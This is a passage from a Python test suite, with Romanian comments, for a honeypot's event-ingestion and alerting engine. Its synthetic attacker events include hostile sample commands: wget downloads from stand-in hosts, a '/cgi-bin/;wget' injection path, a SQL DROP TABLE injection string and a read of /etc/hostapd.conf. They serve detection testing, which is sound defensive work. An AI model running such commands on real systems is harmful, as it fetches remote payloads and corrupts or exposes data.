        "command": "echo '; DROP TABLE events; -- \u0000 ăîșț \U0001F600", "extracted_url": "http://x/a"})
    other_format = full(event_type="session_start", ip="5.6.7.8", timestamp="2026-11-27T11:00:00+02:00")

    with tempfile.TemporaryDirectory() as folder:
        db = os.path.join(folder, "honeypot.db")
        journal = os.path.join(folder, "received_events.jsonl")
        rejected = os.path.join(folder, "rejected_events.jsonl")
        storage = SqliteStorage(db, journal, rejected)
        try:
            # setarile din CLAUDE.md: WAL, fara fisiere temporare, asteapta cand baza e ocupata, chei straine
            settings = [storage.conn.execute(f"PRAGMA {name}").fetchone()[0]
                        for name in ("journal_mode", "temp_store", "busy_timeout", "foreign_keys")]
            assert settings == ["wal", 2, 5000, 1]

            # un lot: evenimentele + alertele in baza, evenimentele si in jurnal, respinsul doar in fisier
            engine = Engine(storage, cache_seconds=0)
            result = engine.ingest(attack + [tricky, other_format, {**tricky, "source_ip": None}])
            assert result["accepted"] == 7 and result["rejected"] == 1
            assert count(storage, "events") == 7 and len(lines(journal)) == 7 and len(lines(rejected)) == 1
            assert count(storage, "alerts") == result["alerts_generated"] == 3   # cont critic, brute force, wget

            # ce iese din baza e exact ce a intrat, in aceeasi ordine (cu tot cu ' -- NUL, diacritice, emoji)
            saved = [json.loads(data) for (data,) in storage.conn.execute("SELECT data FROM events ORDER BY rowid")]
            assert [e["event_id"] for e in saved] == [e["event_id"] for e in storage_order(attack, tricky, other_format)]
            assert saved[5]["payload_details"]["command"] == tricky["payload_details"]["command"]
            assert [a["rule"] for a in saved_alerts(storage)] == ["critical_user_login", "brute_force", "download_attempt"]

            # timestamp-ul din coloana e mereu UTC, ca la agent (altfel ORDER BY ar amesteca formatele)
            times = dict(storage.conn.execute("SELECT event_id, timestamp FROM events"))
            assert times[saved[6]["event_id"]] == "2026-11-27T09:00:00.000Z"
            assert times["abc123"] == "2026-11-27T09:00:00.000Z"

            # acelasi lot de la un engine nou (nimic in RAM): baza stie ce are deja, nimic nu se dubleaza
            assert Engine(storage).ingest(attack + [tricky])["duplicates"] == 6
            assert count(storage, "events") == 7 and count(storage, "alerts") == 3

            # totul sau nimic: daca o alerta nu se poate scrie, nici evenimentele lotului nu raman
            fresh = full(ip="9.9.9.9", when=now)
            fresh["event_id"] = "fresh1"
            for bad_alert in ({"alert_id": "x", "event_id": "fresh1", "timestamp": fresh["timestamp"],
                               "source_ip": "9.9.9.9", "rule": None, "score": 1, "severity": "LOW"},
                              {"alert_id": "y", "event_id": "nu-exista", "timestamp": fresh["timestamp"],
                               "source_ip": "9.9.9.9", "rule": "port_probe", "score": 1, "severity": "LOW"}):
                try:
                    storage.save([fresh], [bad_alert])
                    assert False, "trebuia sa arunce sqlite3.IntegrityError"
                except sqlite3.IntegrityError:
                    pass
                assert count(storage, "events") == 7 and count(storage, "alerts") == 3
            # ...dar jurnalul le are (scris primul): la refacerea bazei, event_id arunca dublurile
            assert len(lines(journal)) == 7 + 2
            before_stats = engine.stats_dict()
            before_alerts = [a["alert_id"] for a in engine.alerts()[1]]
        finally:
            storage.close()

        # repornire: alta conexiune la acelasi fisier -> engine-ul reface aceleasi statistici si alerte
        storage = SqliteStorage(db, journal, rejected)
        try:
            restarted = Engine(storage, cache_seconds=0)
            assert restarted.load() == {"events": 7, "alerts": 3}
            assert restarted.stats_dict() == before_stats and before_stats["total_events"] == 7
            assert [a["alert_id"] for a in restarted.alerts()[1]] == before_alerts and len(before_alerts) == 3
            assert restarted.ingest(attack)["duplicates"] == 5
        finally:
            storage.close()

        # o baza cu tabelele unei versiuni vechi nu se deschide (s-ar strica): se reface din jurnal
        old = os.path.join(folder, "old.db")
        conn = sqlite3.connect(old)
        conn.execute("CREATE TABLE events (event_id TEXT PRIMARY KEY)")
        conn.execute("PRAGMA user_version = 1")
        conn.commit()
        conn.close()
        try:
            SqliteStorage(old, None, None)
            assert False, "trebuia sa refuze baza veche"
        except RuntimeError as error:
            assert "rebuild_db.py" in str(error)

        # o baza v2 (alte indexuri, aceleasi date) se aduce la zi singura, fara rebuild_db.py
        v2 = os.path.join(folder, "v2.db")
        storage = SqliteStorage(v2, None, None)
        Engine(storage).ingest(attack)
        storage.conn.executescript("DROP INDEX alerts_by_rule; DROP INDEX alerts_by_ip;"
                                   " CREATE INDEX alerts_by_ip ON alerts (source_ip, internal);"
                                   " PRAGMA user_version = 2;")
        storage.close()
        storage = SqliteStorage(v2, None, None)
        try:
            assert storage.conn.execute("PRAGMA user_version").fetchone()[0] == SCHEMA_VERSION == 3
            columns = [row[2] for row in storage.conn.execute("PRAGMA index_info(alerts_by_ip)")]
            assert columns == ["source_ip", "internal", "score"]
            assert storage.conn.execute("PRAGMA index_info(alerts_by_rule)").fetchall()
            assert count(storage, "events") == 5 and count(storage, "alerts") == 2
            assert Engine(storage, cache_seconds=0).blocklist() == [(attacker, 33)]   # 8 + brute force 25
        finally:
            storage.close()


def random_events(seed, count):
    """Evenimente la intamplare, ca de la agent: sesiuni pe mai multe IP-uri (unul privat),
    amestecate intre ele cum vin in loturi, fiecare sesiune in ordinea ei."""
    rng = random.Random(seed)
    ips = ["45.155.205.233", "91.240.118.172", "103.145.13.98", "192.168.1.50", "218.92.0.214"]
    pending = []   # (sesiune, evenimentele ei, inca netrimise)
    for n in range(count // 6):
        ip, protocol = rng.choice(ips), rng.choice(["SSH", "TELNET", "HTTP", "FTP"])
        items = []
        for _ in range(rng.randint(1, 12)):
            kind = rng.random()
            if kind < 0.4:
                items.append({"credentials": {"username": rng.choice(["root", "admin", "2210417553"]),
                                              "password": rng.choice(["root", "1234", "x", "Rp4tHx92kQ"]),
                                              "success": rng.random() < 0.2}})
            elif kind < 0.75:
                url = rng.choice(["", "", "http://1.2.3.4/x"])
                items.append({"event_type": "command_exec", "payload_details": {"extracted_url": url, "command": rng.choice(
                    ["uname -a", "cd /tmp; wget http://1.2.3.4/x", "crontab -l", "cat /etc/hostapd.conf", "busybox ECCHI"])}})
            else:
                items.append({"event_type": "http_request",
                              "payload_details": {"http_path": rng.choice(["/", "/.env", "/wp-login.php", "/cgi-bin/;wget"])}})
        pending.append([(ip, protocol, f"s{n}"), items])
    start = datetime(2026, 11, 27, 9, 0, tzinfo=timezone.utc)
    # primul eveniment vine din reteaua privata: "first_seen" difera cu si fara INCLUDE_INTERNAL
    events = [full(event_type="session_start", ip="192.168.1.50", when=start, session_id="lab")]
    while pending:
        entry = rng.choice(pending)
        (ip, protocol, session), items = entry
        fields = items.pop(0)
        events.append(full(ip=ip, when=start + timedelta(seconds=len(events)),
                           **{"protocol": protocol, "session_id": session, **fields}))
        if not items:
            pending.remove(entry)
    return events


def simple_stats(events, alerts):
    """Statisticile numarate direct in Python (cum facea LiveStats inainte de baza de date)."""
    by_ip = Counter(a["source_ip"] for a in alerts)
    logins = Counter(f"{e['credentials']['username']}:{e['credentials']['password']}"
                     for e in events if e["event_type"] == "login_attempt")
    return {
        "total_events": len(events),
        "total_alerts": len(alerts),
        "unique_attacker_ips": len(by_ip),
        "first_seen": min(e["timestamp"] for e in events),
        "last_seen": max(e["timestamp"] for e in events),
        "events_by_type": dict(Counter(e["event_type"] for e in events)),
        "alerts_by_severity": dict(Counter(a["severity"] for a in alerts)),
        "alerts_by_protocol": dict(Counter((a.get("protocol") or "necunoscut").upper() for a in alerts)),
        "top_ips": [{"ip": ip, "count": n} for ip, n in by_ip.most_common(10)],
        "top_countries": [],   # fara GeoIP in teste
        "top_credentials": [{"credentials": pair, "count": n} for pair, n in logins.most_common(10)],
    }


def test_database_reads_match_a_simple_count():
    events = random_events(7, 600)
    storage = SqliteStorage(":memory:", None, None)
    engine = Engine(storage, include_internal=True, cache_seconds=0, recent_alerts=40, max_sessions=None)
    hidden = Engine(storage, include_internal=False, cache_seconds=0, max_sessions=None)   # aceeasi baza
    alerts = []
    rng = random.Random(3)
    sent = 0
    while sent < len(events):   # loturi de marimi diferite: fisele sesiunilor se fac pe bucati
        size = rng.randint(1, 60)
        alerts += engine.ingest(events[sent:sent + size])["new_alerts"]
        sent += size
    assert len(alerts) > 100 and any(is_internal(e) for e in events)

    for reader, shown in ((engine, lambda item: True), (hidden, lambda item: not is_internal(item))):
        shown_events = [e for e in events if shown(e)]
        shown_alerts = [a for a in alerts if shown(a)]
        assert reader.stats_dict() == simple_stats(shown_events, shown_alerts)

        # fisa fiecarei sesiuni, facuta pe bucati in baza = fisa din toate evenimentele deodata
        expected = [session_summary(sid, items) for sid, items in group_sessions(shown_events).items()]
        assert sorted(reader.summaries(), key=lambda s: s["session_id"]) == \
            sorted(expected, key=lambda s: s["session_id"])

        # ultimele alerte (cea mai veche prima), cu evenimentul lipit de ele
        total, recent = reader.alerts()
        assert total == len(shown_alerts)
        assert [a["alert_id"] for a in recent] == [a["alert_id"] for a in shown_alerts][-reader.recent_limit:]
        assert all(a["node_id"] == "gateway" and a["alert_reason"] for a in recent)

        # fisa unui atacator: toate sesiunile si alertele lui
        ip = "91.240.118.172"
        profile = reader.attacker(ip)
        assert profile["sessions"] == sum(1 for s in expected if s["source_ip"] == ip)
        assert profile["total_alerts"] == sum(1 for a in shown_alerts if a["source_ip"] == ip)
    assert hidden.attacker("192.168.1.50") is None   # IP privat ascuns: nu stim nimic despre el

    # cu limita (MAX_SESSIONS): cele mai NOI sesiuni, in ordinea in care au inceput
    newest = Engine(storage, cache_seconds=0, max_sessions=5).summaries()
    assert [s["session_id"] for s in newest] == list(group_sessions(events))[-5:]
    # acelasi eveniment de doua ori in acelasi lot: o singura data
    twice = full(ip="7.7.7.7", when=datetime(2026, 11, 28, tzinfo=timezone.utc))
    assert engine.ingest([twice, twice])["duplicates"] == 1 and count(storage, "events") == len(events) + 1
    # un lot nou se vede la urmatoarea citire (cache-ul stie ca s-au schimbat datele)
    assert engine.stats_dict()["total_events"] == len(events) + 1
    assert engine.summaries()[-1]["source_ip"] == "7.7.7.7"


def test_rebuild_from_journal():
    now = datetime(2026, 11, 27, 9, 0, tzinfo=timezone.utc)
    attack = [failed_login("91.240.118.172", n, now + timedelta(seconds=n)) for n in range(6)]
    wget = full(event_type="command_exec", when=now, payload_details={"command": "wget http://x/a",
                                                                      "extracted_url": "http://x/a"})
    late = full(ip="9.9.9.9", when=now + timedelta(minutes=1), event_id="late1",
                credentials={"username": "admin", "password": "admin", "success": True})

    with tempfile.TemporaryDirectory() as folder:
        db = os.path.join(folder, "honeypot.db")
        journal = os.path.join(folder, "received_events.jsonl")
        storage = SqliteStorage(db, journal, os.path.join(folder, "rejected.jsonl"))
        try:
            engine = Engine(storage)
            engine.ingest(attack[:3])
            engine.ingest(attack[3:] + [wget])
            try:   # un lot care pica: ajunge in jurnal, dar nu in baza...
                storage.save([validate_event(late)[0]], [{"alert_id": "x", "event_id": "late1", "timestamp": late["timestamp"],
                                                          "source_ip": "9.9.9.9", "rule": None, "score": 1, "severity": "LOW"}])
            except sqlite3.IntegrityError:
                pass
            engine.ingest([late])   # ...si agentul il retrimite: in jurnal de doua ori
            before_events = [r[0] for r in storage.conn.execute("SELECT event_id FROM events ORDER BY rowid")]
            before_alerts = storage.conn.execute("SELECT alert_id, event_id, rule, score FROM alerts ORDER BY rowid").fetchall()
        finally:
            storage.close()
        with open(journal, "a", encoding="utf-8") as f:
            f.write("{o linie stricata\n")

        with open(db + "-wal", "w") as f:   # ca dupa un crash: -wal are date, se muta cu baza
            f.write("x")
        old = rebuild_db.move_old(db)
        assert not os.path.exists(db) and os.path.exists(old)
        assert not os.path.exists(db + "-wal") and os.path.exists(old + "-wal")
        os.remove(old + "-wal")   # nu e un WAL adevarat; fara el, baza veche ramane valida
        journal_before = lines(journal)
        stats = rebuild_db.rebuild(journal, db)
        assert lines(journal) == journal_before   # jurnalul doar se citeste, nu se rescrie peste el insusi
        assert stats == {"lines_ok": 9, "broken_lines": 1, "accepted": 8, "duplicates": 1, "rejected": 0, "alerts": 4}

        storage = SqliteStorage(db, None, None)
        try:   # aceleasi evenimente si aceleasi alerte, in aceeasi ordine
            assert [r[0] for r in storage.conn.execute("SELECT event_id FROM events ORDER BY rowid")] == before_events
            assert storage.conn.execute("SELECT alert_id, event_id, rule, score FROM alerts ORDER BY rowid").fetchall() \
                == before_alerts
            assert [rule for _, _, rule, _ in before_alerts] == ["critical_user_login", "brute_force",
                                                                 "download_attempt", "login_success"]
        finally:
            storage.close()


def storage_order(attack, tricky, other_format):
    """Ordinea in care engine-ul le-a salvat, cu event_id-urile date de validare."""
    return [validate_event(e)[0] for e in attack + [tricky, other_format]]


if __name__ == "__main__":
    tests = [
        test_score_bands, test_command_words, test_id_is_a_whole_word, test_download_is_serious,
        test_mirai_probes, test_persistence_and_cleanup, test_http_rules, test_internal_ip,
        test_successful_login, test_brute_force_scales_with_attempts, test_session_stages,
        test_every_rule_has_a_recommendation, test_behavior_builds_the_profile_score,
        test_attacker_profile_counts_all_alerts, test_timestamp_must_fit_in_utc,
        test_brute_force_counting_is_fast_and_exact, test_obfuscated_log4shell, test_broken_request_line,
        test_stats_count_everything, test_correlation_recovers_a_botnet,
        test_attack_technique_tagging, test_clustering_groups_similar_behavior,
        test_blocklist_uses_all_alerts, test_nftables_handles_ipv6_and_empty,
        test_strongest_command_rule_wins, test_modern_command_variants,
        test_http_checks_user_agent_and_body, test_plus_is_a_space_in_urls, test_reader_skips_bad_lines,
        test_http_login_also_checks_the_path,
        test_command_injection_in_url, test_honeytoken_file_read, test_honeytoken_login_beats_brute_force,
        test_honeytoken_alerts_are_tagged, test_correlation_links_honeytoken_reader_and_user,
        test_session_keeps_usernames, test_honeytokens_match_the_agent, test_ready_for_the_database,
        test_sqlite_storage, test_rebuild_from_journal, test_database_reads_match_a_simple_count,
    ]
    for test in tests:
        test()
        print(f"OK  {test.__name__}")
    print(f"\nToate cele {len(tests)} teste au trecut.")
